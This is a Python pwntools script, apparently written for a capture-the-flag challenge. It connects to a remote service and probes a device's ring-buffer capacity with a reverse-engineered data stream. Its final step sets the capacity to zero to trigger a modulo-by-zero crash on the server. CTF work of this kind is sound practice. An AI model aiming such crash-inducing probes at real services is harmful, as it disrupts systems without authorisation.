#!/usr/bin/env python3

from pwn import *
import re

HOST = "tcp.sasc.tf"
PORT = 6767

context.log_level = "info"

SN = b"SHCTDDJ0000001"


def recv_menu(io):
    """
    Drain output until the menu prompt appears.
    Uses a timeout so we never hang forever if the
    remote state differs from expectations.
    """
    data = b""

    while True:
        chunk = io.recv(timeout=0.5)

        if not chunk:
            break

        data += chunk

        if b">> " in data:
            break

    return data


def menu(io, choice):
    data = recv_menu(io)

    if data:
        print(data.decode(errors="replace"), end="")

    log.info(f"MENU -> {choice}")
    io.sendline(str(choice).encode())


def add_device(io):
    menu(io, 3)

    data = io.recvuntil(b">> ", timeout=2)
    print(data.decode(errors="replace"), end="")

    log.info(f"SERIAL -> {SN!r}")
    io.sendline(SN)

    data = recv_menu(io)
    print(data.decode(errors="replace"), end="")


def edit_dat_capacity(io, capacity):
    """
    Option 4 -> TDDJ serial -> dat -> capacity
    """

    menu(io, 4)

    data = io.recvuntil(b">> ", timeout=2)
    print(data.decode(errors="replace"), end="")

    io.sendline(SN)

    data = io.recvuntil(b">> ", timeout=2)
    print(data.decode(errors="replace"), end="")

    log.info(f"FIELD -> dat")
    io.sendline(b"dat")

    data = io.recv(timeout=1)
    print(data.decode(errors="replace"), end="")

    log.info(f"CAPACITY -> {capacity}")
    io.sendline(str(capacity).encode())

    data = recv_menu(io)
    print(data.decode(errors="replace"), end="")

    return data


def make_dat(values):
    """
    Option-6 TDDJ dat stream.

    Format reconstructed from the RE:

        <serial_len>:<serial>
        d
        <field_len>:<field>
        l
            f<float>q
            ...
        q
        q
    """

    body = b"l"

    for value in values:
        body += b"f"
        body += str(value).encode()
        body += b"q"

    body += b"q"

    payload = (
        str(len(SN)).encode()
        + b":"
        + SN
        + b"d"
        + b"3:dat"
        + body
        + b"q"
    )

    return payload


def send_dat(io, values):
    menu(io, 6)

    data = io.recvuntil(b">> ", timeout=2)
    print(data.decode(errors="replace"), end="")

    payload = make_dat(values)

    log.info(f"DAT -> {values}")
    log.info(f"STREAM -> {payload!r}")

    io.sendline(payload)

    data = recv_menu(io)
    print(data.decode(errors="replace"), end="")

    return data


def get_state(io):
    menu(io, 2)

    data = io.recvuntil(b">> ", timeout=2)
    print(data.decode(errors="replace"), end="")

    log.info(f"SERIAL -> {SN!r}")
    io.sendline(SN)

    data = recv_menu(io)

    text = data.decode(errors="replace")

    print(text, end="")

    m = re.search(
        r"\* Values\s*: (.*)",
        text
    )

    if m:
        values = m.group(1).strip()
        log.success(f"VALUES = {values}")
        return values

    log.warning("Could not parse Values")
    return None


def main():

    io = remote(HOST, PORT)

    log.success(f"Connected to {HOST}:{PORT}")

    # Initial banner/menu
    recv_menu(io)

    # ---------------------------------------------------------
    # Create device
    # ---------------------------------------------------------

    log.info("Creating TDDJ")
    add_device(io)

    # ---------------------------------------------------------
    # Initial state
    # ---------------------------------------------------------

    log.info("Initial state")
    get_state(io)

    # ---------------------------------------------------------
    # Capacity tests
    # ---------------------------------------------------------

    capacities = [
        1,
        2,
        4,
        8,
        15,
        16,
        17,
    ]

    for capacity in capacities:

        print()
        log.info("=" * 60)
        log.info(f"TESTING CAPACITY = {capacity}")
        log.info("=" * 60)

        # Resize dat
        edit_dat_capacity(io, capacity)

        # Send more values than the capacity so the ring behavior
        # becomes visible.
        values = list(range(1, capacity + 4))

        send_dat(io, values)

        # Read resulting state
        get_state(io)

    # ---------------------------------------------------------
    # Large boundary
    # ---------------------------------------------------------

    print()
    log.info("=" * 60)
    log.info("TESTING MAXIMUM CAPACITY = 16384")
    log.info("=" * 60)

    edit_dat_capacity(io, 16384)

    send_dat(
        io,
        list(range(1, 33))
    )

    get_state(io)

    # ---------------------------------------------------------
    # Zero test LAST
    #
    # This may terminate/crash the target because the RE showed
    # modulo-by-capacity behavior.
    # ---------------------------------------------------------

    print()
    log.info("=" * 60)
    log.info("TESTING CAPACITY = 0")
    log.info("=" * 60)

    edit_dat_capacity(io, 0)

    log.info("Attempting a small dat update")

    try:
        send_dat(io, [1])
        get_state(io)

    except (EOFError, BrokenPipeError):
        log.success(
            "Connection closed after zero-capacity test"
        )

    io.close()


if __name__ == "__main__":
    main()
